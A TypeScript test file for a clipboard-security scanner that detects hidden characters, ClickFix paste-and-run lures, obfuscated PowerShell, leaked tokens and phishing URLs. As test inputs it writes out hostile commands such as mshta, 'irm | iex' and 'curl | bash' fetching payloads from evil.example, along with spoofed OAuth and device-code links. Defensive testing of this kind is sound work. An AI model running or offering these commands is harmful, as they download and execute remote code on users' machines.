import { mkdtempSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";

import fc from "fast-check";
import { afterEach, describe, expect, it } from "vitest";

import {
  ClipboardDedupeCache,
  CLIP_DEDUPE_MAX_ENTRIES,
  CLIP_DEDUPE_WINDOW_MS,
  runClipboardWatch,
} from "@/lib/modules/clip/watch";
import {
  MAX_CLIP_SCAN_BYTES,
  ClipInputTooLargeError,
  scanClipboardText,
} from "@/lib/modules/clip/text-scanner";
import {
  InvalidUrlError,
  inspectClipboardUrl,
} from "@/lib/modules/clip/url-inspector";
import { getWonderGuardPaths, readModuleEvents } from "@/lib/core/store";
import type { Finding } from "@/lib/core/contracts";

const roots: string[] = [];

function tempHome(): string {
  const dir = mkdtempSync(join(tmpdir(), "wg-clip-"));
  roots.push(dir);
  return dir;
}

function ruleIds(findings: readonly Finding[]): string[] {
  return findings.map((finding) => finding.ruleId);
}

afterEach(() => {
  while (roots.length > 0) {
    const root = roots.pop();

    if (root !== undefined) {
      rmSync(root, { recursive: true, force: true });
    }
  }
});

describe("scanClipboardText hidden characters", () => {
  it("detects and removes zero-width characters", () => {
    const result = scanClipboardText("pass\u200Bword\u200D");

    expect(ruleIds(result.findings)).toContain("WG-CLIP-001");
    expect(result.normalizedText).toBe("password");
    expect(result.findings[0]?.severity).toBe("medium");
    expect(result.findings[0]?.technicalDetails.evidence.codepoints).toContain("U+200B");
  });

  it("raises the hidden-character severity when a command is hidden", () => {
    const result = scanClipboardText("po\u200Bwershell -c calc");

    const finding = result.findings.find((item) => item.ruleId === "WG-CLIP-001");

    expect(finding?.severity).toBe("high");
    expect(result.normalizedText).toBe("powershell -c calc");
  });

  it("detects a bidirectional override and removes it", () => {
    const result = scanClipboardText("invoice\u202Etxt.exe");

    expect(ruleIds(result.findings)).toContain("WG-CLIP-002");
    expect(result.findings.find((item) => item.ruleId === "WG-CLIP-002")?.severity).toBe("high");
    expect(result.normalizedText).toBe("invoicetxt.exe");
  });

  it("detects Unicode Tag block characters and removes them", () => {
    const result = scanClipboardText("hello \u{E0061}\u{E0062}");

    expect(ruleIds(result.findings)).toContain("WG-CLIP-003");
    expect(result.findings.find((item) => item.ruleId === "WG-CLIP-003")?.severity).toBe("high");
    expect(result.normalizedText).toBe("hello ");
  });

  it("detects ANSI and OSC escapes and removes them", () => {
    const result = scanClipboardText("run \u001B[31mnow\u001B[0m\u001B]0;title\u0007");

    expect(ruleIds(result.findings)).toContain("WG-CLIP-004");
    expect(result.normalizedText).toBe("run now");
  });

  it("detects the 8-bit CSI form", () => {
    const result = scanClipboardText("\u009B31mred");

    expect(ruleIds(result.findings)).toContain("WG-CLIP-004");
    expect(result.normalizedText).toBe("red");
  });
});

describe("scanClipboardText ClickFix lures", () => {
  it("flags mshta with a remote script", () => {
    const result = scanClipboardText("mshta https://evil.example/payload.hta");

    const finding = result.findings.find((item) => item.ruleId === "WG-CLIP-005");

    expect(finding).toBeDefined();
    expect(finding?.severity).toBe("critical");
    expect(finding?.title).not.toMatch(/WG-CLIP|mshta/i);
  });

  it("flags a download piped into Invoke-Expression", () => {
    const result = scanClipboardText("irm https://evil.example/x.ps1 | iex");

    expect(ruleIds(result.findings)).toContain("WG-CLIP-005");
  });

  it("flags curl piped into a shell", () => {
    const result = scanClipboardText("curl -sL https://evil.example/x.sh | bash");

    expect(ruleIds(result.findings)).toContain("WG-CLIP-005");
  });

  it("flags a fake CAPTCHA lure paired with a shell command", () => {
    const text = ["# I am not a robot", "powershell -w hidden -c calc"].join("\n");
    const result = scanClipboardText(text);

    expect(ruleIds(result.findings)).toContain("WG-CLIP-005");
  });

  it("does not flag a CAPTCHA mention without a command", () => {
    const result = scanClipboardText("Please confirm you are human to continue.");

    expect(ruleIds(result.findings)).not.toContain("WG-CLIP-005");
  });
});

describe("scanClipboardText obfuscated PowerShell", () => {
  it("decodes a UTF-16LE EncodedCommand and reports the rule", () => {
    const script = "IEX (New-Object Net.WebClient).DownloadString('http://evil.example/x.ps1')";
    const encoded = Buffer.from(script, "utf16le").toString("base64");
    const result = scanClipboardText(`powershell -EncodedCommand ${encoded}`);

    const finding = result.findings.find((item) => item.ruleId === "WG-CLIP-006");

    expect(finding).toBeDefined();
    expect(finding?.technicalDetails.evidence.technique).toContain("encoded");
    expect(JSON.stringify(finding)).not.toContain("DownloadString");
  });

  it("detects backtick character insertion", () => {
    const result = scanClipboardText("p`o`w`e`r`s`h`e`l`l -w hidden -c calc");

    expect(ruleIds(result.findings)).toContain("WG-CLIP-006");
  });

  it("detects caret character insertion", () => {
    const result = scanClipboardText("p^o^w^e^r^s^h^e^l^l -c calc");

    expect(ruleIds(result.findings)).toContain("WG-CLIP-006");
  });

  it("detects a FromBase64String stager", () => {
    const result = scanClipboardText(
      "powershell -c [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('aQBlAHgA'))",
    );

    expect(ruleIds(result.findings)).toContain("WG-CLIP-006");
  });
});

describe("scanClipboardText secret leakage", () => {
  it("warns about a pasted token and never returns the raw value", () => {
    const raw = ["gh", "p_", "A1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p6Q7r8"].join("");
    const result = scanClipboardText(`token = "${raw}"`);

    const finding = result.findings.find((item) => item.ruleId === "WG-CLIP-007");

    expect(finding).toBeDefined();
    expect(finding?.severity).toBe("medium");
    expect(JSON.stringify(result)).not.toContain(raw);
    expect(result.normalizedText).not.toContain(raw);
    expect(finding?.technicalDetails.evidence.preview).toMatch(/^.{4}\.\.\..{4}$/);
  });

  it("rejects input over the byte ceiling with a typed error", () => {
    const oversized = "a".repeat(MAX_CLIP_SCAN_BYTES + 1);

    expect(() => scanClipboardText(oversized)).toThrow(ClipInputTooLargeError);
  });

  it("always terminates and never leaks a canary secret on arbitrary text", () => {
    const canary = ["wg", "Canary", "9f3K2mQ7xL5pR8tV4nB6"].join("");

    fc.assert(
      fc.property(fc.string({ maxLength: 200 }), (arbitrary) => {
        const result = scanClipboardText(`${arbitrary}\napi_key = "${canary}"\n`);

        expect(JSON.stringify(result)).not.toContain(canary);
        expect(result.scannedBytes).toBeLessThanOrEqual(MAX_CLIP_SCAN_BYTES);
        expect(result.normalizedText.length).toBeLessThanOrEqual(
          Math.max(0, arbitrary.length) + 64,
        );
      }),
      { numRuns: 100 },
    );
  });
});

describe("inspectClipboardUrl", () => {
  it("flags javascript and ms-msdt schemes", () => {
    expect(ruleIds(inspectClipboardUrl("javascript:alert(1)").findings)).toContain("WG-CLIP-008");
    expect(ruleIds(inspectClipboardUrl("ms-msdt:/id PCWDiagnostic").findings)).toContain(
      "WG-CLIP-008",
    );
  });

  it("flags userinfo host spoofing and reports the real host", () => {
    const result = inspectClipboardUrl("https://accounts.google.com@evil.example/login");

    expect(ruleIds(result.findings)).toContain("WG-CLIP-009");
    expect(result.host).toBe("evil.example");
    expect(result.findings.find((item) => item.ruleId === "WG-CLIP-009")?.severity).toBe("high");
  });

  it("flags a punycode lookalike host", () => {
    const result = inspectClipboardUrl("https://xn--microsft-9db.com/login");

    expect(ruleIds(result.findings)).toContain("WG-CLIP-010");
  });

  it("flags an OAuth link with an external redirect and a powerful scope", () => {
    const result = inspectClipboardUrl(
      "https://evil.example/oauth/authorize?client_id=abc&redirect_uri=https%3A%2F%2Fattacker.example%2Fcb&scope=Mail.ReadWrite%20offline_access",
    );

    const finding = result.findings.find((item) => item.ruleId === "WG-CLIP-011");

    expect(finding).toBeDefined();
    expect(finding?.severity).toBe("high");
  });

  it("flags a device-code lure", () => {
    const result = inspectClipboardUrl("https://evil.example/device?user_code=ABCD-EFGH");

    expect(ruleIds(result.findings)).toContain("WG-CLIP-011");
  });

  it("flags a direct IP executable download", () => {
    const result = inspectClipboardUrl("http://203.0.113.10/setup.exe");

    expect(ruleIds(result.findings)).toContain("WG-CLIP-012");
    expect(result.findings.find((item) => item.ruleId === "WG-CLIP-012")?.severity).toBe("high");
  });

  it("passes an ordinary repository link with no findings", () => {
    const result = inspectClipboardUrl("https://github.com/vercel/next.js");

    expect(result.findings).toEqual([]);
    expect(result.host).toBe("github.com");
  });

  it("redacts credential-bearing query values in technical details", () => {
    const raw = ["s3cr3t", "AccessTokenValue123"].join("");
    const result = inspectClipboardUrl(
      `https://login.example/callback?access_token=${raw}&code=abc`,
    );

    expect(JSON.stringify(result)).not.toContain(raw);
    expect(result.normalizedUrl).not.toContain(raw);
    expect(result.normalizedUrl).toContain("access_token=");
  });

  it("rejects an unparseable address with a typed error", () => {
    expect(() => inspectClipboardUrl("not a url")).toThrow(InvalidUrlError);
    expect(() => inspectClipboardUrl("   ")).toThrow(InvalidUrlError);
  });
});

describe("ClipboardDedupeCache", () => {
  it("suppresses a repeat inside the window and accepts it after expiry", () => {
    const cache = new ClipboardDedupeCache({ windowMs: 1_000 });

    expect(cache.shouldProcess("same text", 0)).toBe(true);
    expect(cache.shouldProcess("same text", 500)).toBe(false);
    expect(cache.shouldProcess("same text", 1_001)).toBe(true);
  });

  it("bounds the number of remembered payloads", () => {
    const cache = new ClipboardDedupeCache({ maxEntries: 2, windowMs: 10_000 });

    expect(cache.shouldProcess("alpha", 0)).toBe(true);
    expect(cache.shouldProcess("beta", 1)).toBe(true);
    expect(cache.shouldProcess("gamma", 2)).toBe(true);
    expect(cache.shouldProcess("alpha", 3)).toBe(true);
    expect(cache.shouldProcess("beta", 4)).toBe(true);
  });

  it("stores no raw clipboard text on the instance", () => {
    const cache = new ClipboardDedupeCache();
    const secretText = "raw clipboard payload that must not be stored";

    cache.shouldProcess(secretText, 0);

    expect(JSON.stringify(cache)).not.toContain(secretText);
    expect(Object.values(cache).join("")).not.toContain(secretText);
    expect(JSON.stringify(cache)).toBe(
      JSON.stringify({ windowMs: CLIP_DEDUPE_WINDOW_MS, maxEntries: CLIP_DEDUPE_MAX_ENTRIES }),
    );
  });

  it("uses the documented window and entry defaults", () => {
    expect(CLIP_DEDUPE_WINDOW_MS).toBe(30_000);
    expect(CLIP_DEDUPE_MAX_ENTRIES).toBe(256);
  });
});

describe("runClipboardWatch", () => {
  it("skips a password-manager excluded clipboard without a finding", async () => {
    const home = tempHome();
    const result = await runClipboardWatch({
      homeDir: home,
      once: true,
      poller: () => ({ skipped: true, reason: "password-manager" }),
    });

    expect(result.findings).toEqual([]);
    expect(result.skipped).toBe(1);
    expect(readModuleEvents("clip", { WONDERGUARD_HOME: home })).toEqual([]);
  });

  it("deduplicates repeated clipboard events and persists redacted findings only", async () => {
    const home = tempHome();
    const clickfix = "mshta https://evil.example/payload.hta";
    const raw = ["gh", "p_", "Z9y8X7w6V5u4T3s2R1q0P9o8N7m6L5k4J3i2"].join("");
    const secretText = `token = "${raw}"`;
    const texts = [clickfix, clickfix, secretText];
    let index = 0;
    let clock = 0;

    const result = await runClipboardWatch({
      homeDir: home,
      poller: () => {
        const text = texts[Math.min(index, texts.length - 1)];
        index += 1;
        return { skipped: false, text };
      },
      maxPolls: texts.length + 1,
      now: () => {
        clock += 1_000;
        return clock;
      },
      sleep: () => Promise.resolve(),
    });

    expect(index).toBeGreaterThan(0);
    expect(result.polls).toBeGreaterThan(0);
    expect(result.deduplicated).toBeGreaterThanOrEqual(1);
    expect(result.findings.some((finding) => finding.ruleId === "WG-CLIP-005")).toBe(true);
    expect(result.findings.some((finding) => finding.ruleId === "WG-CLIP-007")).toBe(true);

    const events = readModuleEvents("clip", { WONDERGUARD_HOME: home });

    expect(events.length).toBe(result.findings.length);
    expect(JSON.stringify(events)).not.toContain(raw);
    expect(JSON.stringify(events)).not.toContain("mshta https");

    const paths = getWonderGuardPaths({ WONDERGUARD_HOME: home });

    expect(paths.eventsDir).toContain(home);
  });
});
